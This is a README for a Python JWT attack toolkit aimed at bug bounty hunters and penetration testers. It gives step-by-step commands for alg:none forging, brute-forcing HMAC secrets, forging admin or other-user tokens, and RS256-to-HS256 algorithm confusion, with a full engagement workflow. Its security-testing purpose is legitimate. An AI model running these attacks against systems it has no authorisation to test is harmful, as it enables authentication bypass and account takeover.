# JWTBreaker — JWT Security Testing Toolkit

A Python toolkit for testing JWT authentication vulnerabilities.

Implements four real attack techniques — alg:none, secret cracking,
token forging, and algorithm confusion — all from scratch using only
Python's standard library. No external packages, no pip install.

Built for bug bounty hunting and authorised penetration testing.

---

## What is a JWT and why does it matter

JWT stands for JSON Web Token. It's the most common authentication
mechanism in modern web apps and APIs. When you log in somewhere,
the server creates a token that looks like this:

```
eyJhbGciOiJIUzI1NiJ9.eyJ1c2VyIjoiam9obiIsInJvbGUiOiJ1c2VyIn0.abc123
       HEADER                        PAYLOAD                    SIGNATURE
```

Three parts, separated by dots. Base64 decoded they look like:

```json
Header:  {"alg": "HS256", "typ": "JWT"}
Payload: {"user": "john", "role": "user", "exp": 1700000000}
```

The payload is NOT encrypted. Anyone can read it.
Only the signature is supposed to stop tampering.

If the signature is weak, missing, or not properly verified —
an attacker can modify the payload, forge a token, and become admin.
That's what this tool tests for.

---

## Requirements

Just Python 3. Nothing else.

```bash
python3 --version   # 3.6+ works fine
```

---

## Installation

```bash
git clone https://github.com/yourusername/jwtbreaker.git
cd jwtbreaker
```

No virtual environment. No pip install. Just clone and run.

---

## Commands

```
decode   <token>                        Decode and analyse a JWT
none     <token>                        Run alg:none attack
crack    <token> [wordlist.txt]         Brute-force the HMAC secret
forge    <token> <secret> [key=value]   Forge a new token with modified claims
confuse  <token> <pubkey.pem>           RS256 to HS256 algorithm confusion
scan     <url>                          Find JWTs on a live target URL
```

---

## How to use each command

---

### decode — Read what's inside a JWT

The first thing you do with any JWT. Understand what's in it before attacking it.

```bash
python3 jwt_attacker.py decode eyJhbGciOiJIUzI1NiJ9.eyJ1c2VyIjoiam9obiIsInJvbGUiOiJ1c2VyIn0.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c
```

Output tells you:
- What algorithm is being used (HS256, RS256, none)
- Every claim in the payload — user ID, role, email, expiry
- Whether the token is expired or expiring soon
- Which claims are privilege-related (role, admin, is_admin, group, scope)
- What attack to try next based on the algorithm

If you see `alg: none` in the output — the token has no signature at all.
If you see `role: user` — that's a target for privilege escalation.
If there's no `exp` claim — the token never expires.

---

### none — Remove the signature entirely

Tests if the server accepts tokens with no signature.

```bash
python3 jwt_attacker.py none eyJhbGciOiJIUzI1NiJ9.eyJ1c2VyIjoiam9obiIsInJvbGUiOiJ1c2VyIn0.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c
```

This generates 6 token variants (none, None, NONE, nOnE, nonE, NoNe) because
some libraries do case-sensitive checks. It also auto-generates escalated versions
where privilege claims like `role` are changed to `admin`.

Take the output tokens, swap your JWT in Burp Suite, and see what the server returns.
If it comes back 200 OK — that's a Critical finding. Authentication bypass with no credentials.

This is CVE-2015-9235 and it's still found in real apps today.

**What to do with the output:**
1. Copy a forged token from the terminal output
2. In Burp Suite: Repeater → change `Authorization: Bearer <old>` to `Authorization: Bearer <forged>`
3. Send the request
4. HTTP 200 = vulnerable. Report it immediately.

---

### crack — Brute-force the HMAC secret

If the token uses HS256, HS384, or HS512, it's signed with a secret string.
If that secret is weak, you can find it by trying candidates one by one.

With your own wordlist:
```bash
python3 jwt_attacker.py crack eyJhbGci... /usr/share/wordlists/rockyou.txt
```

Without a wordlist (tries 80 built-in common secrets first):
```bash
python3 jwt_attacker.py crack eyJhbGci...
```

While it's running you'll see live progress:

```
  [*] Starting crack — 14,344,391 candidates to try...

  [ 12.4%]    1,786,234 / 14,344,391  |  198,423/sec  |  ETA: 63s
```

If it finds the secret:

```
  [!!! SECRET FOUND !!!]
  Secret key : 'supersecret'

  Auto-forged admin token (PoC):
  eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiam9obiIsInJvbGUiOiJhZG1pbiJ9.xxxxx
```

It automatically generates a proof-of-concept admin token for you.

**Good wordlists to try:**
- `/usr/share/wordlists/rockyou.txt` — most common passwords
- The target's company name, domain name, app name (devs often use these)
- Common JWT defaults: `secret`, `password`, `jwt_secret`, `your-256-bit-secret`, `changeme`

**After finding the secret**, use the forge command to create whatever token you need.

---

### forge — Create any token you want

Once you have the secret (from cracking, from GitHub leak, from a .env file),
use this to create tokens with modified claims.

Change role to admin:
```bash
python3 jwt_attacker.py forge eyJhbGci... mysecretkey role=admin
```

Change user ID to access someone else's account:
```bash
python3 jwt_attacker.py forge eyJhbGci... mysecretkey user_id=1
```

Change multiple claims at once:
```bash
python3 jwt_attacker.py forge eyJhbGci... mysecretkey role=admin user=administrator exp=9999999999
```

The tool will:
1. Show you the original payload
2. Show what changed (with arrow → showing old → new)
3. Output the new signed token
4. Save everything to a file

The forged token is cryptographically valid. The server cannot tell it apart from a real one.

**Common claims worth modifying:**

| Claim | What to try |
|-------|------------|
| `role` | `admin`, `administrator`, `superuser`, `staff` |
| `is_admin` | `true` |
| `user_id` | `1` (usually the first admin account) |
| `email` | `admin@company.com` |
| `plan` | `enterprise`, `premium` |
| `exp` | `9999999999` (year 2286 — token never expires) |

---

### confuse — RS256 to HS256 algorithm confusion

This one is more advanced. It targets applications using RS256 (RSA-based JWT).

RS256 uses two keys:
- Private key to sign (only the server has this)
- Public key to verify (this is shared publicly)

The confusion attack works because some JWT libraries have a bug where they
don't check *which* algorithm the token claims to use. If you change the token's
algorithm from RS256 to HS256 and sign it using the PUBLIC KEY as the HMAC secret,
the server verifies it using... the public key as the HMAC secret.
Since you have the public key too, your token passes verification.

First get the public key. It's usually here:

```bash
curl https://target.com/.well-known/jwks.json
curl https://target.com/api/auth/certs
curl https://target.com/oauth/public_key
```

Save it as `pubkey.pem`, then run:

```bash
python3 jwt_attacker.py confuse eyJhbGci... pubkey.pem
```

The tool will change alg to HS256, escalate any privilege claims,
remove the expiry, sign using the public key as the HMAC secret,
and output the forged token.

This is CVE-2016-10555 and it's been found in production applications at major companies.

---

### scan — Find JWTs on a live URL

Useful when you're not sure where the JWT is. Fetches a URL and looks for tokens in:
- Cookies (`token`, `jwt`, `access_token`, `auth_token`, `id_token`)
- Response headers (`Authorization`, `X-Auth-Token`)
- JSON response body (any string matching the JWT pattern)
- Also checks for exposed JWKS endpoints

```bash
python3 jwt_attacker.py scan https://example.com/api/profile
```

If it finds a token, it immediately decodes it and tells you what attack to run next:

```
  [+] Found 1 JWT token!

  ── Token #1  [Cookie: access_token] ──────────────────────────────
  eyJhbGciOiJIUzI1NiJ9.eyJ1c2VyIjoiam9...

  Algorithm : HS256
  Payload   : {"user": "john", "role": "user", "exp": 1700000000}
  [VALID]              Expires: 2025-03-01 12:00 UTC (847h remaining)
  [PRIV_CLAIM]         Privilege claim found: 'role' = "user"

  Recommended attacks:
  → crack:  python3 jwt_attacker.py crack "eyJhbGci..." rockyou.txt
  → none:   python3 jwt_attacker.py none  "eyJhbGci..."
```

---

## Full workflow example

This is how you'd use it during a real engagement:

**Step 1** — Log in to the target app, grab your JWT from browser DevTools
(Application → Cookies, or Network tab → request headers)

**Step 2** — Decode it to understand what you're working with
```bash
python3 jwt_attacker.py decode eyJhbGci...
```

**Step 3a** — If algorithm is HS256, try cracking the secret
```bash
python3 jwt_attacker.py crack eyJhbGci... rockyou.txt
```

**Step 3b** — Always try alg:none regardless of algorithm
```bash
python3 jwt_attacker.py none eyJhbGci...
```

**Step 3c** — If algorithm is RS256, get the public key and try confusion
```bash
curl https://target.com/.well-known/jwks.json > keys.json
# extract the PEM from the JWKS, save as pubkey.pem
python3 jwt_attacker.py confuse eyJhbGci... pubkey.pem
```

**Step 4** — If you found the secret, forge an admin token
```bash
python3 jwt_attacker.py forge eyJhbGci... foundsecret role=admin
```

**Step 5** — Test the forged token in Burp Suite Repeater
Replace the old token in the `Authorization: Bearer` header
and check if the server accepts it.

---

## Understanding the attacks

### Why alg:none works

The JWT spec originally allowed `"alg": "none"` meaning the token needs no signature.
Some libraries still honour this and skip verification entirely.
An attacker removes the signature, sets alg to none, modifies the payload,
and the server accepts it without verifying anything.

A token with alg:none ends with a dot but nothing after it:
```
eyJhbGciOiJub25lIn0.eyJyb2xlIjoiYWRtaW4ifQ.
```
Notice the trailing dot — that's the empty signature.

### Why cracking works

HMAC-SHA256 is just a keyed hash. The server computes:
`signature = HMAC-SHA256(header.payload, secret_key)`

To verify, you recompute the same thing and compare.
If the secret is weak, you can try candidates until one produces the same signature.

The tool uses `hmac.compare_digest()` for comparison — this is constant-time
which matters here because we don't want timing attacks affecting our own tool.

### Why algorithm confusion works

The vulnerable code looks like:

```python
# Insecure — doesn't check the algorithm field
def verify(token, server_key):
    return jwt.decode(token, server_key)  # uses whatever alg the token claims
```

When you change the token to claim HS256, the library uses `server_key`
as the HMAC secret. Since `server_key` is the public RSA key, and you also
have the public key, you can produce a matching signature.

---

## Output files

Each attack saves its results to a file in the current directory:

| Attack | Output file |
|--------|------------|
| none | `none_attack_<timestamp>.txt` |
| crack (if found) | Shown in terminal + PoC token |
| forge | `forged_jwt_<timestamp>.txt` |
| confuse | `confusion_attack_<timestamp>.txt` |

---

## Responsible use

- Only test tokens from applications you have permission to test
- Bug bounty: confirm JWTs are in scope before testing
- Always have written authorisation for professional engagements
- Report findings responsibly through proper disclosure channels

---

## How it's built

Everything from scratch using Python's standard library:

- `base64` — URL-safe base64 encode/decode with manual padding
- `hmac` — HMAC signing and constant-time verification
- `hashlib` — SHA256, SHA384, SHA512 hash functions
- `json` — Parsing JWT header and payload
- `ssl` — HTTPS connections for live scanning
- `urllib.request` — HTTP requests for the scan command
- `http.client` — Raw HTTP connections

No PyJWT. No cryptography library. No requests.
Every byte of JWT processing is written from scratch.

---

## CVE references

- CVE-2015-9235 — alg:none vulnerability in multiple JWT libraries
- CVE-2016-10555 — Algorithm confusion (RS256 → HS256) in jwt-simple

---

## License

For educational purposes and authorised security testing only.
